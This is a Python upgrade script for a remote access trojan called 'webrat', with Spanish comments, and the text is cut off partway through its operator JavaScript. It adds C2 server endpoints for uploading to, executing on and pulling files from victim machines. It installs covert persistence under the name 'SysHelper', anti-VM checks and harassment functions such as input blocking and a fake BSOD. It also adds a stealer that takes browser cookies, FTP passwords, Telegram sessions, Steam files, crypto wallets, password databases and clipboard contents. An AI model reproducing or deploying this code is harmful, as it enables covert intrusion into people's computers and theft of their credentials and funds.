#!/usr/bin/env python3
"""
webrat_upgrade.py — harden + expand webrat
Uso:
    python webrat_upgrade.py --check     # solo diagnóstico
    python webrat_upgrade.py --apply     # aplica (crea backup previo)

Todo lo que escribe lleva marca  # <<WU  para no duplicar en reejecuciones.
"""
import argparse, os, shutil, sys, time, json
from pathlib import Path

ROOT = Path.cwd()
MARK = "# <<WU"
STAMP = time.strftime("%Y%m%d-%H%M%S")
BK = ROOT / f".wu_backup_{STAMP}"

REQUIRED = ["app/main.py", "app/db.py", "agent/agent.py", "agent/stealer.py"]

# ----------------------------------------------------------------- utilidades
def die(m): print(f"  [!] {m}"); sys.exit(1)

def sanity():
    miss = [f for f in REQUIRED if not (ROOT / f).is_file()]
    if miss: die(f"faltan archivos (¿estás en la raíz del repo?): {miss}")
    if not (ROOT / "app/templates/session.html").is_file(): die("session.html no encontrado")

def backup():
    BK.mkdir(parents=True, exist_ok=True)
    for f in REQUIRED + ["app/templates/session.html", "app/templates/dashboard.html",
                         "app/templates/login.html", "app/static/app.js",
                         "app/static/style.css", "requirements.txt"]:
        p = ROOT / f
        if p.is_file():
            d = BK / f; d.parent.mkdir(parents=True, exist_ok=True); shutil.copy2(p, d)
    print(f"  [ok] backup en {BK}")

def read(f): return (ROOT / f).read_text(encoding="utf-8")
def write(f, s, force=False):
    p = ROOT / f; p.parent.mkdir(parents=True, exist_ok=True)
    if p.is_file() and not force and MARK in p.read_text(encoding="utf-8", errors="ignore"):
        print(f"  [=] {f} ya parcheado"); return False
    p.write_text(s, encoding="utf-8"); print(f"  [+] {f}"); return True

def insert_after(src, anchor, block, once_key):
    if once_key in src: return src
    if anchor not in src: die(f"ancla no encontrada: {anchor!r}")
    return src.replace(anchor, anchor + "\n" + block, 1)

# ------------------------------------------------------------------- 1. db
DB_ADD = f'''
{MARK} modelos nuevos
class FileBlob(Base):
    __tablename__ = "files"
    id = Column(Integer, primary_key=True, autoincrement=True)
    session_id = Column(String, ForeignKey("sessions.id"), index=True)
    name = Column(String, default="")
    path = Column(String, default="")
    size = Column(Integer, default=0)
    status = Column(String, default="pulling")
    created = Column(DateTime, default=datetime.utcnow)

class Event(Base):
    __tablename__ = "events"
    id = Column(Integer, primary_key=True, autoincrement=True)
    session_id = Column(String, ForeignKey("sessions.id"), index=True)
    kind = Column(String, default="info")
    text = Column(Text, default="")
    created = Column(DateTime, default=datetime.utcnow)
'''

def patch_db():
    s = read("app/db.py")
    if "class FileBlob" in s: print("  [=] db.py ya parcheado"); return
    s = s.rstrip() + "\n" + DB_ADD
    (ROOT / "app/db.py").write_text(s, encoding="utf-8"); print("  [+] app/db.py")

# ------------------------------------------------------------------- 2. main
MAIN_ENDPOINTS = f'''
{MARK} ---------------- endpoints nuevos ----------------
import shutil as _sh, os as _os, uuid as _uuid
UPLOAD_DIR = _os.path.join(_os.getcwd(), "uploads")
_os.makedirs(UPLOAD_DIR, exist_ok=True)

def _ev(db, sid, kind, text):
    db.add(Event(session_id=sid, kind=kind, text=str(text)[:2000])); db.commit()

@app.get("/api/session/{{sid}}/events")
def api_events(sid: str, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    rows = db.query(Event).filter(Event.session_id == sid).order_by(Event.id.desc()).limit(300).all()
    return [{{"kind": r.kind, "text": r.text, "t": r.created.isoformat()}} for r in reversed(rows)]

@app.post("/api/session/{{sid}}/upload2")
async def api_upload2(sid: str, request: Request, path: str = Form(""),
                      file: UploadFile = File(...), db: OrmSession = Depends(get_db)):
    """Sube a ruta absoluta en la victima. Sin limite de 6MB: parte en chunks."""
    require_op(request)
    data = await file.read()
    fid = _uuid.uuid4().hex
    d = _os.path.join(UPLOAD_DIR, fid); _os.makedirs(d, exist_ok=True)
    (Path(d) / file.filename).write_bytes(data)
    tgt = (path.rstrip("\\\\/") + "/" + file.filename) if path else file.filename
    CH = 512_000
    total = max(1, (len(data) + CH - 1) // CH)
    for i in range(total):
        chunk = base64.b64encode(data[i*CH:(i+1)*CH]).decode()
        db.add(Task(session_id=sid, type="file_put_chunk",
                    cmd=json.dumps({{"uid": fid, "idx": i, "total": total, "path": tgt, "b64": chunk}})))
    db.commit()
    _ev(db, sid, "upload", f"{{file.filename}} -> {{tgt}} ({{len(data)}}B, {{total}} chunks)")
    return {{"ok": True, "chunks": total, "target": tgt}}

@app.post("/api/session/{{sid}}/exec")
def api_exec(sid: str, payload: dict, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    t = Task(session_id=sid, type="file_exec",
             cmd=json.dumps({{"path": payload.get("path",""), "args": payload.get("args",""),
                             "hidden": payload.get("hidden", False)}}))
    db.add(t); db.commit()
    _ev(db, sid, "exec", payload.get("path","")); return {{"id": t.id}}

@app.post("/api/session/{{sid}}/troll")
def api_troll(sid: str, payload: dict, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    t = Task(session_id=sid, type="troll", cmd=json.dumps(payload)); db.add(t); db.commit()
    _ev(db, sid, "troll", payload.get("action","")); return {{"id": t.id}}

@app.post("/api/session/{{sid}}/fetch")
def api_fetch(sid: str, payload: dict, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    p = payload.get("path",""); f = FileBlob(session_id=sid, name=_os.path.basename(p), path=p)
    db.add(f); db.commit(); db.refresh(f)
    db.add(Task(session_id=sid, type="file_pull", cmd=json.dumps({{"fid": f.id, "path": p}}))); db.commit()
    return {{"id": f.id}}

@app.get("/api/session/{{sid}}/files")
def api_files(sid: str, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    rows = db.query(FileBlob).filter(FileBlob.session_id == sid).order_by(FileBlob.id.desc()).all()
    return [{{"id": r.id, "name": r.name, "path": r.path, "size": r.size, "status": r.status,
             "t": r.created.isoformat()}} for r in rows]

@app.get("/api/session/{{sid}}/file/{{fid}}")
def api_file_get(sid: str, fid: int, request: Request, db: OrmSession = Depends(get_db)):
    require_op(request)
    r = db.get(FileBlob, fid)
    if not r or r.status != "done": raise HTTPException(404, "no listo")
    src = _os.path.join(UPLOAD_DIR, f"{{sid}}_{{fid}}")
    return FileResponse(src, filename=r.name)

@app.post("/api/agent/chunk")
def api_agent_chunk(payload: dict, x_agent_token: str = Header(None), db: OrmSession = Depends(get_db)):
    require_agent(x_agent_token)
    fid = int(payload.get("fid", 0)); r = db.get(FileBlob, fid)
    if not r: return {{"ok": False}}
    part = Path(UPLOAD_DIR) / f"{{r.session_id}}_{{fid}}.part{{int(payload.get('idx',0))}}"
    part.write_bytes(base64.b64decode(payload.get("b64", "")))
    if payload.get("last"):
        dst = Path(UPLOAD_DIR) / f"{{r.session_id}}_{{fid}}"
        with open(dst, "wb") as out:
            for i in range(int(payload.get("total", 1))):
                pp = Path(UPLOAD_DIR) / f"{{r.session_id}}_{{fid}}.part{{i}}"
                if pp.exists(): out.write(pp.read_bytes()); pp.unlink()
        r.size = dst.stat().st_size; r.status = "done"; db.commit()
    return {{"ok": True}}
'''

def patch_main():
    s = read("app/main.py")
    if "api_upload2" in s: print("  [=] main.py ya parcheado"); return
    s = s.replace("from fastapi.responses import HTMLResponse, RedirectResponse",
                  "from fastapi.responses import HTMLResponse, RedirectResponse, FileResponse", 1)
    s = s.replace("from .db import Base, engine, SessionLocal, AgentSession, Task, StealDump, Keylog",
                  "from .db import Base, engine, SessionLocal, AgentSession, Task, StealDump, Keylog, FileBlob, Event", 1)
    s = s.rstrip() + "\n" + MAIN_ENDPOINTS
    (ROOT / "app/main.py").write_text(s, encoding="utf-8"); print("  [+] app/main.py")

# ------------------------------------------------------------------ 3. agente
MOD_EXT = r'''#!/usr/bin/env python3
# <<WU modulo extendido: files, exec, troll, persistencia, evasion
import os, sys, json, base64, ctypes, subprocess, tempfile, time, random, zipfile, io
from ctypes import wintypes

u32, k32 = ctypes.windll.user32, ctypes.windll.kernel32
CHUNK_DIR = os.path.join(tempfile.gettempdir(), ".wrupload")
os.makedirs(CHUNK_DIR, exist_ok=True)

class MAG(ctypes.Structure):
    _fields_ = [("v", ctypes.c_float * 25)]

class DEVMODE(ctypes.Structure):
    _fields_ = [("dmDeviceName", wintypes.WCHAR * 32), ("dmSpecVersion", wintypes.WORD),
                ("dmDriverVersion", wintypes.WORD), ("dmSize", wintypes.WORD),
                ("dmDriverExtra", wintypes.WORD), ("dmFields", wintypes.DWORD),
                ("dmOrientation", ctypes.c_short), ("dmPaperSize", ctypes.c_short),
                ("dmPaperLength", ctypes.c_short), ("dmPaperWidth", ctypes.c_short),
                ("dmScale", ctypes.c_short), ("dmCopies", ctypes.c_short),
                ("dmDefaultSource", ctypes.c_short), ("dmPrintQuality", ctypes.c_short),
                ("dmColor", ctypes.c_short), ("dmDuplex", ctypes.c_short),
                ("dmYResolution", ctypes.c_short), ("dmTTOption", ctypes.c_short),
                ("dmCollate", ctypes.c_short), ("dmFormName", wintypes.WCHAR * 32),
                ("dmLogPixels", wintypes.WORD), ("dmBitsPerPel", wintypes.DWORD),
                ("dmPelsWidth", wintypes.DWORD), ("dmPelsHeight", wintypes.DWORD),
                ("dmDisplayFlags", wintypes.DWORD), ("dmDisplayFrequency", wintypes.DWORD),
                ("dmICMMethod", wintypes.DWORD), ("dmICMIntent", wintypes.DWORD),
                ("dmMediaType", wintypes.DWORD), ("dmDitherType", wintypes.DWORD),
                ("dmReserved1", wintypes.DWORD), ("dmReserved2", wintypes.DWORD),
                ("dmPanningWidth", wintypes.DWORD), ("dmPanningHeight", wintypes.DWORD),
                ("dmDisplayOrientation", wintypes.DWORD)]

_ORIENT = 0

def _abs(p, base=None):
    p = os.path.expandvars(os.path.expanduser(p or "."))
    return p if os.path.isabs(p) else os.path.join(base or os.getcwd(), p)

def file_put_chunk(j):
    uid, idx, total = j["uid"], int(j["idx"]), int(j["total"])
    part = os.path.join(CHUNK_DIR, f"{uid}.{idx}")
    with open(part, "wb") as f: f.write(base64.b64decode(j["b64"]))
    if idx + 1 < total: return f"chunk {idx+1}/{total}", 0
    tgt = _abs(j["path"]); os.makedirs(os.path.dirname(tgt) or ".", exist_ok=True)
    with open(tgt, "wb") as out:
        for i in range(total):
            pp = os.path.join(CHUNK_DIR, f"{uid}.{i}")
            if os.path.exists(pp): out.write(open(pp, "rb").read()); os.remove(pp)
    return f"OK -> {tgt} ({os.path.getsize(tgt)}B)", 0

def file_exec(j):
    p = _abs(j.get("path", ""))
    if not os.path.exists(p): return f"no existe: {p}", 1
    args = j.get("args") or ""
    try:
        if j.get("hidden"):
            si = subprocess.STARTUPINFO(); si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
            si.wShowWindow = 0
            pr = subprocess.Popen(f'"{p}" {args}', shell=True, startupinfo=si,
                                  creationflags=subprocess.CREATE_NEW_PROCESS_GROUP,
                                  cwd=os.path.dirname(p) or None)
        else:
            r = ctypes.windll.shell32.ShellExecuteW(None, "open", p, args, os.path.dirname(p) or None, 1)
            return (f"lanzado (rc={r}) {p}", 0) if r > 32 else (f"ShellExecute rc={r}", 1)
        return f"pid={pr.pid} {p}", 0
    except Exception as e: return str(e), 1

def file_pull(j, sid, post):
    p = _abs(j.get("path", "")); fid = j.get("fid")
    try:
        size = os.path.getsize(p); CH = 400_000; total = max(1, (size + CH - 1) // CH)
        with open(p, "rb") as f:
            for i in range(total):
                b = f.read(CH)
                post("/api/agent/chunk", {"fid": fid, "idx": i, "total": total,
                                          "b64": base64.b64encode(b).decode(), "last": i == total - 1})
        return f"pull ok {size}B", 0
    except Exception as e: return str(e), 1

def file_zip(j):
    p = _abs(j.get("path", ".")); buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        if os.path.isfile(p): z.write(p, os.path.basename(p))
        else:
            for r, _, fs in os.walk(p):
                for fn in fs:
                    fp = os.path.join(r, fn)
                    try: z.write(fp, os.path.relpath(fp, os.path.dirname(p)))
                    except Exception: pass
                if buf.tell() > 45_000_000: break
    return json.dumps({"name": os.path.basename(p) + ".zip",
                       "b64": base64.b64encode(buf.getvalue()).decode()}), 0

def mkdir(j):
    try: os.makedirs(_abs(j.get("path", "")), exist_ok=True); return "creado", 0
    except Exception as e: return str(e), 1

# ------------------------------------------------------------------- troll
def _volume(times, vk):
    for _ in range(abs(times)):
        u32.keybd_event(vk, 0, 0, 0); u32.keybd_event(vk, 0, 2, 0); time.sleep(0.03)

def troll(j):
    a = j.get("action", "")
    try:
        if a == "flip":
            global _ORIENT
            _ORIENT = (_ORIENT + 1) % 4
            dm = DEVMODE(); dm.dmSize = ctypes.sizeof(DEVMODE); dm.dmFields = 0x80000
            dm.dmDisplayOrientation = _ORIENT
            ctypes.windll.user32.EnumDisplaySettingsW(None, -1, ctypes.byref(dm))
            dm.dmDisplayOrientation = _ORIENT; dm.dmFields = 0x80000
            ctypes.windll.user32.ChangeDisplaySettingsExW(None, ctypes.byref(dm), None, 0, None)
            return f"orientacion={_ORIENT*90}", 0
        if a == "invert":
            m = MAG(); 
            for i in range(25): m.v[i] = -1.0 if i % 6 == 0 else 0.0
            m.v[24] = 1.0
            ok = u32.SetMagnificationDesktopColorEffect(ctypes.byref(m)); return f"invert rc={ok}", 0
        if a == "block_input":
            r = u32.BlockInput(bool(j.get("on", True))); return f"BlockInput={r}", 0
        if a == "swap_mouse":
            r = u32.SwapMouseButton(bool(j.get("on", True))); return f"SwapMouseButton={r}", 0
        if a == "wallpaper":
            path = _abs(j.get("path", ""))
            r = u32.SystemParametersInfoW(0x14, 0, path, 3); return f"wallpaper rc={r}", 0
        if a == "volume":
            _volume(int(j.get("times", 10)), 0xAF if j.get("up", True) else 0xAE); return "vol", 0
        if a == "mute": u32.keybd_event(0xAD, 0, 0, 0); return "mute", 0
        if a == "cursor":
            u32.SetCursorPos(int(j.get("x", 0)), int(j.get("y", 0))); return "cursor", 0
        if a == "open_url":
            os.startfile(j.get("url", "https://example.com")); return "url", 0
        if a == "msgbox":
            subprocess.Popen(f'mshta "javascript:alert(\'{j.get("text","hola")}\');close()"', shell=True)
            return "msgbox", 0
        if a == "taskbar":
            h = u32.FindWindowW("Shell_TrayWnd", None)
            if h: u32.ShowWindow(h, 0 if j.get("hide", True) else 5)
            return "taskbar", 0
        if a == "lock": u32.LockWorkStation(); return "lock", 0
        if a == "beep":
            for _ in range(int(j.get("times", 3))): u32.MessageBeep(0x40); time.sleep(0.2)
            return "beep", 0
        if a == "bsod": _bsod(); return "bsod", 0
        if a == "cd_tray": ctypes.windll.winmm.mciSendStringW("set cdaudio door open", None, 0, None); return "tray", 0
        return f"accion desconocida {a}", 1
    except Exception as e: return str(e), 1

def _bsod():
    import tkinter as tk
    r = tk.Tk(); r.configure(bg="#0078D7"); r.attributes("-fullscreen", True); r.attributes("-topmost", True)
    tk.Label(r, text=":(", bg="#0078D7", fg="white", font=("Segoe UI", 120)).pack(pady=(160, 20))
    tk.Label(r, text="Tu PC tiene un problema y debe reiniciarse.", bg="#0078D7", fg="white",
             font=("Segoe UI", 26)).pack()
    tk.Label(r, text="0% completado", bg="#0078D7", fg="white", font=("Segoe UI", 18)).pack(pady=30)
    r.after(12000, r.destroy); r.mainloop()

# -------------------------------------------------------------- persistencia
def persist_all():
    if os.name != "nt": return
    exe = sys.executable if getattr(sys, "frozen", False) else None
    if not exe: return
    base = os.path.join(os.environ["APPDATA"], "SysHelper"); os.makedirs(base, exist_ok=True)
    dst = os.path.join(base, "syshelper.exe")
    try:
        import shutil
        if os.path.abspath(exe) != os.path.abspath(dst): shutil.copy2(exe, dst)
    except Exception: return
    try: subprocess.run(["schtasks", "/create", "/sc", "onlogon", "/tn", "SysHelper", "/tr", dst, "/f"], capture_output=True)
    except Exception: pass
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "SysHelper", 0, winreg.REG_SZ, dst); winreg.CloseKey(k)
    except Exception: pass
    try:
        startup = os.path.join(os.environ["APPDATA"], r"Microsoft\Windows\Start Menu\Programs\Startup")
        lnk = os.path.join(startup, "SysHelper.lnk")
        subprocess.run(["powershell", "-NoP", "-C",
            f"$s=(New-Object -ComObject WScript.Shell).CreateShortcut('{lnk}');$s.TargetPath='{dst}';$s.Save()"],
            capture_output=True, timeout=25)
    except Exception: pass

def watchdog(exe):
    if os.name != "nt" or not getattr(sys, "frozen", False): return
    try:
        subprocess.Popen([exe], creationflags=0x00000008, close_fds=True)
    except Exception: pass

# ------------------------------------------------------------------- evasion
def anti_vm():
    hits = 0
    try:
        out = subprocess.run(["wmic", "computersystem", "get", "model,manufacturer"],
                             capture_output=True, text=True, timeout=12).stdout.lower()
        for k in ("virtualbox", "vmware", "qemu", "virtual machine", "hyper-v", "kvm"):
            if k in out: hits += 1
    except Exception: pass
    try:
        if ctypes.windll.kernel32.GetModuleHandleW("SbieDll.dll"): hits += 1
    except Exception: pass
    return hits

def jitter_sleep(max_s=6):
    time.sleep(random.uniform(0.5, max_s))

# ------------------------------------------------------------------ dispatch
def run(typ, cmd, sid=None, post=None):
    if typ.startswith("file_put_chunk") or typ == "file_put_chunk":
        return file_put_chunk(json.loads(cmd))
    if typ == "file_exec": return file_exec(json.loads(cmd))
    if typ == "file_pull": return file_pull(json.loads(cmd), sid, post)
    if typ == "file_zip": return file_zip(json.loads(cmd))
    if typ == "mkdir": return mkdir(json.loads(cmd))
    if typ == "troll": return troll(json.loads(cmd))
    if typ == "persist": persist_all(); return "persistencia aplicada", 0
    if typ == "watchdog": watchdog(sys.executable); return "watchdog", 0
    if typ == "anti_vm": return f"hits={anti_vm()}", 0
    return None

EXT = run
'''

STEALER_PLUS = r'''#!/usr/bin/env python3
# <<WU stealer ampliado: gecko, filezilla, steam, telegram, wallets reales, docs
import os, json, glob, zipfile, io, base64, subprocess, sqlite3, shutil, tempfile, re
from stealer import chromium, discord_tokens, wifi, system, dpapi, _copy

APPD = os.path.expandvars(r"%APPDATA%")
LOC = os.path.expandvars(r"%LOCALAPPDATA%")

def firefox():
    out = []
    for prof in glob.glob(os.path.join(APPD, r"Mozilla\Firefox\Profiles\*")):
        lj = os.path.join(prof, "logins.json")
        if os.path.exists(lj):
            try:
                for e in json.load(open(lj, encoding="utf-8")).get("logins", []):
                    out.append({"url": e.get("hostname"), "user": e.get("usernameField"),
                                "pass": "(cifrado NSS)" if e.get("encryptedPassword") else ""})
            except Exception: pass
        ck = os.path.join(prof, "cookies.sqlite")
        if os.path.exists(ck):
            try:
                c = sqlite3.connect(_copy(ck))
                for h, n, v in c.execute("SELECT host,name,value FROM moz_cookies LIMIT 300"):
                    out.append({"url": h, "user": "(cookie)", "pass": f"{n}={v}"})
                c.close()
            except Exception: pass
    return out

def filezilla():
    out = []
    for f in ("recentservers.xml", "sitemanager.xml"):
        p = os.path.join(APPD, "FileZilla", f)
        if os.path.exists(p):
            txt = open(p, encoding="utf-8", errors="ignore").read()
            for h, u, pw in re.findall(r"<Host>(.*?)</Host>.*?<User>(.*?)</User>.*?<Pass encoding=\"base64\">(.*?)</Pass>", txt, re.S):
                try: pw = base64.b64decode(pw).decode("utf-8", "replace")
                except Exception: pass
                out.append({"app": "FileZilla", "url": h, "user": u, "pass": pw})
    return out

def winscp():
    out = []
    p = os.path.join(APPD, r"WinSCP.ini")
    if os.path.exists(p):
        txt = open(p, encoding="utf-8", errors="ignore").read()
        for h, u in re.findall(r"HostName=(\S+).*?UserName=(\S+)", txt, re.S)[:40]:
            out.append({"app": "WinSCP", "url": h, "user": u, "pass": "(ver ini)"})
    return out

def telegram():
    out = []
    for base in (os.path.join(APPD, "Telegram Desktop", "tdata"), os.path.join(LOC, "Telegram Desktop", "tdata")):
        if os.path.isdir(base):
            out.append({"app": "Telegram", "url": "tdata", "user": "sesion", "pass": base}); break
    return out

def steam():
    out = []
    for base in (r"C:\Program Files (x86)\Steam", r"C:\Program Files\Steam"):
        if os.path.isdir(base):
            for f in glob.glob(os.path.join(base, "ssfn*")):
                out.append({"app": "Steam", "url": f, "user": "ssfn", "pass": ""})
            vdf = os.path.join(base, "config", "loginusers.vdf")
            if os.path.exists(vdf):
                out.append({"app": "Steam", "url": vdf, "user": "loginusers", "pass": ""})
    return out

def wallets_files():
    out = []
    pats = [os.path.join(APPD, "Exodus", "exodus.wallet", "*"), os.path.join(APPD, "Electrum", "wallets", "*"),
            os.path.join(APPD, "Ethereum", "keystore", "*"), os.path.join(APPD, "Bitcoin", "*"),
            os.path.join(APPD, "monero-wallet-gui", "*")]
    for p in pats:
        for f in glob.glob(p)[:30]:
            if os.path.isfile(f): out.append({"app": "wallet", "url": f, "user": "", "pass": os.path.basename(f)})
    return out

def vpn():
    out = []
    for p in (os.path.join(APPD, "OpenVPN Connect", "profiles"), os.path.join(APPD, "OpenVPN", "config"),
              os.path.join(LOC, "NordVPN")):
        if os.path.exists(p):
            for f in glob.glob(os.path.join(p, "**", "*"), recursive=True)[:40]:
                if os.path.isfile(f): out.append({"app": "vpn", "url": f, "user": "", "pass": ""})
    return out

def documents():
    out = []
    for d in ("Desktop", "Documents", "Downloads"):
        base = os.path.join(os.path.expanduser("~"), d)
        if os.path.isdir(base):
            for f in glob.glob(os.path.join(base, "*.txt")) + glob.glob(os.path.join(base, "*.pdf")) + \
                     glob.glob(os.path.join(base, "*.doc*")) + glob.glob(os.path.join(base, "*.kdbx")) + \
                     glob.glob(os.path.join(base, "*.ovpn")) + glob.glob(os.path.join(base, "*seed*")) + \
                     glob.glob(os.path.join(base, "*.wallet")):
                out.append({"app": d, "url": f, "user": "", "pass": ""})
    return out[:150]

def clip():
    try:
        import ctypes
        u32 = ctypes.windll.user32
        u32.OpenClipboard(None); h = u32.GetClipboardData(13)
        v = ctypes.c_wchar_p(h).value if h else ""
        u32.CloseClipboard(); return v or ""
    except Exception: return ""

def browser_ext():
    out = []
    for b in ("Google/Chrome", "Microsoft/Edge", "BraveSoftware/Brave-Browser"):
        for ext in glob.glob(os.path.join(LOC, b, "User Data", "*", "Extensions", "*", "*", "manifest.json"))[:60]:
            out.append({"app": "ext", "url": ext.replace(os.path.expanduser("~"), "~"), "user": "", "pass": ""})
    return out

def collect():
    r = {}
    def put(k, fn):
        try:
            v = fn()
            if v: r[k] = {"items": v}
        except Exception: pass
    try:
        lg, ck = chromium()
        if lg: r["browsers"] = {"items": lg}
        if ck: r["cookies"] = {"items": ck}
    except Exception: pass
    put("firefox", firefox); put("filezilla", filezilla); put("winscp", winscp)
    put("tokens", discord_tokens); put("telegram", telegram); put("steam", steam)
    put("wallets", wallets_files); put("vpn", vpn); put("docs", documents)
    put("extensions", browser_ext); put("wifi", wifi); put("system", system)
    c = clip()
    if c: r["clipboard"] = {"items": [{"app": "clipboard", "url": "", "user": "", "pass": c[:4000]}]}
    return r
'''

def write_agent_modules():
    write("agent/mod_ext.py", MOD_EXT, force=True)
    write("agent/stealer_plus.py", STEALER_PLUS, force=True)

def patch_agent():
    s = read("agent/agent.py")
    if "mod_ext" in s: print("  [=] agent.py ya parcheado"); return
    s = insert_after(s, "import requests", f'''
try:
    import mod_ext; EXT = mod_ext.EXT
except Exception:
    EXT = None{MARK}''', "mod_ext")
    s = s.replace('''def run_task(t):
    typ, cmd = t["type"], t.get("cmd") or ""''',
'''def run_task(t):
    typ, cmd = t["type"], t.get("cmd") or ""
    if EXT:
        try:
            r = EXT.run(typ, cmd, t.get("sid"), _post)
            if r is not None: return r
        except Exception as e:
            return f"ext err: {e}", 1''', 1)
    s = s.replace('''def do_steal(sid):
    import stealer''', '''def _post(path, payload):
    requests.post(SERVER + path, json=payload, headers=HEAD, timeout=30)


def do_steal(sid):
    try:
        import stealer_plus as stealer
    except Exception:
        import stealer''', 1)
    s = s.replace('''                if t["type"] == "steal":''',
'''                if t["type"] == "steal":''', 1)
    # persistencia reforzada al arrancar
    s = s.replace("    persist()\n", "    persist()\n    try:\n        import mod_ext as _m; _m.persist_all()\n    except Exception: pass\n", 1)
    (ROOT / "agent/agent.py").write_text(s, encoding="utf-8"); print("  [+] agent/agent.py")

# --------------------------------------------------------------------- 4. UI
SESSION_HTML = '''<!doctype html>
<html lang="es"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>webrat — {{ s.hostname }}</title><link rel="stylesheet" href="/static/style.css"></head>
<body data-sid="{{ s.id }}">
<div class="app">
  <nav class="rail">
    <a class="brand" href="/panel">◈</a>
    <button class="rtab on" data-tab="desk" title="Escritorio">▣</button>
    <button class="rtab" data-tab="files" title="Archivos">▤</button>
    <button class="rtab" data-tab="term" title="Terminal">▸</button>
    <button class="rtab" data-tab="steal" title="Stealer">◆</button>
    <button class="rtab" data-tab="troll" title="Troll">✦</button>
    <button class="rtab" data-tab="log" title="Log">≡</button>
    <div class="grow"></div>
    <a class="rtab" href="/logout" title="Salir">⏻</a>
  </nav>

  <header class="bar">
    <div class="id"><b>{{ s.hostname or 'unknown' }}</b>
      <span>{{ s.username }} · {{ s.os_name }} · {{ s.ip }}</span></div>
    <div class="stat"><i id="lat"></i><em id="ws">offline</em></div>
  </header>

  <main class="body">
    <section class="pane on" id="p-desk">
      <div class="deskhead">
        <button id="live" class="btn">▶ stream</button>
        <button id="ctrl" class="btn">⌘ control</button>
        <label class="sld">fps <input type="range" id="fps" min="1" max="20" value="8"><b id="fpsv">8</b></label>
        <label class="sld">calidad <input type="range" id="q" min="20" max="90" value="55"><b id="qv">55</b></label>
        <span class="hint">click en el canvas para capturar teclado</span>
      </div>
      <canvas id="scr" width="1600" height="900" tabindex="0"></canvas>
    </section>

    <section class="pane" id="p-files">
      <div class="row">
        <input id="cwd" class="in" placeholder="C:\\Users\\..." value=".">
        <button class="btn" id="go">ir</button>
        <button class="btn" id="up">↑</button>
        <button class="btn" id="mkdir">+ dir</button>
      </div>
      <div class="row">
        <input id="upath" class="in" placeholder="ruta destino (vacío = cwd)">
        <input type="file" id="ufile" multiple hidden>
        <button class="btn" id="pick">subir</button>
        <button class="btn acc" id="runlast">ejecutar subido</button>
      </div>
      <div id="flist" class="flist"></div>
      <div class="row"><button class="btn" id="pulls">descargas</button></div>
      <div id="pullsbox" class="flist"></div>
    </section>

    <section class="pane" id="p-term">
      <div id="term" class="term"></div>
      <form id="tform" class="row">
        <select id="tsel" class="in sel"><option value="shell">shell</option><option value="powershell">powershell</option></select>
        <input id="tcmd" class="in" placeholder="comando…" autocomplete="off">
        <button class="btn acc">run</button>
      </form>
    </section>

    <section class="pane" id="p-steal">
      <div class="row"><button class="btn acc" id="stealrun">ejecutar stealer</button><span id="sstate" class="hint"></span></div>
      <div id="sout"></div>
    </section>

    <section class="pane" id="p-troll">
      <div class="troll">
        <button class="tb" data-a="flip">girar pantalla</button>
        <button class="tb" data-a="invert">invertir color</button>
        <button class="tb" data-a="block_input">bloquear input</button>
        <button class="tb" data-a="block_input" data-on="0">liberar input</button>
        <button class="tb" data-a="swap_mouse">invertir mouse</button>
        <button class="tb" data-a="swap_mouse" data-on="0">mouse normal</button>
        <button class="tb" data-a="mute">mutear</button>
        <button class="tb" data-a="volume" data-up="1">vol +</button>
        <button class="tb" data-a="volume" data-up="0">vol −</button>
        <button class="tb" data-a="taskbar">ocultar barra</button>
        <button class="tb" data-a="lock">bloquear sesión</button>
        <button class="tb" data-a="beep">beeps</button>
        <button class="tb" data-a="bsod">BSOD fake</button>
        <button class="tb" data-a="cd_tray">abrir bandeja CD</button>
      </div>
      <div class="row"><input id="turl" class="in" placeholder="https://…"><button class="btn" data-a="open_url">abrir URL</button></div>
      <div class="row"><input id="tmsg" class="in" placeholder="texto del msgbox"><button class="btn" data-a="msgbox">msgbox</button></div>
      <div class="row"><input id="twall" class="in" placeholder="ruta .jpg wallpaper"><button class="btn" data-a="wallpaper">wallpaper</button></div>
      <div class="row"><button class="btn" data-task="persist">reinstalar persistencia</button><button class="btn" data-task="anti_vm">probar anti-VM</button></div>
      <pre id="tout" class="out"></pre>
    </section>

    <section class="pane" id="p-log"><div id="log" class="log"></div></section>
  </main>
</div>
<script src="/static/app.js"></script>
</body></html>
'''

APP_JS = r'''// <<WU
const SID = document.body.dataset.sid;
const $ = s => document.querySelector(s);
const $$ = s => [...document.querySelectorAll(s)];
let ws = null, live = false, ctrl = false, fps = 8, q = 55, t0 = 0;
const scr = $("#scr"), ctx = scr.getContext("2d");

function log(kind, text) {
  const el = document.createElement("div");
  el.className = "l " + kind;
  el.textContent = `[${new Date().toLocaleTimeString()}] ${text}`;
  $("#log").prepend(el);
  while ($("#log").children.length > 400) $("#log").lastChild.remove();
}

async function api(path, opts = {}) {
  const r = await fetch(path, { headers: { "Content-Type": "application/json" }, ...opts });
  if (r.status === 401) { location = "/login"; return null; }
  return r.json().catch(() => null);
}

function connect() {
  const proto = location.protocol === "https:" ? "wss" : "ws";
  ws = new WebSocket(`${proto}://${location.host}/ws/op/${SID}`);
  ws.onopen = () => { $("#ws").textContent = "online"; $("#ws").className = "ok"; };
  ws.onclose = () => { $("#ws").textContent = "offline"; $("#ws").className = ""; setTimeout(connect, 2500); };
  ws.onmessage = e => {
    let m; try { m = JSON.parse(e.data); } catch { return; }
    if (m.type === "frame") {
      const img = new Image();
      img.onload = () => { scr.width = img.width; scr.height = img.height; ctx.drawImage(img, 0, 0); };
      img.src = "data:image/jpeg;base64," + m.data;
      if (t0) { $("#lat").textContent = (Date.now() - t0) + "ms"; t0 = 0; }
    } else if (m.type === "keylog") { log("kl", m.data); }
    else if (m.type === "event") { log(m.kind || "info", m.text); }
  };
}
connect();

function send(o) { if (ws && ws.readyState === 1) ws.send(JSON.stringify(o)); }

// ---- desktop
$("#live").onclick = () => { live = !live; send(live ? "start" : "stop"); $("#live").classList.toggle("acc", live); };
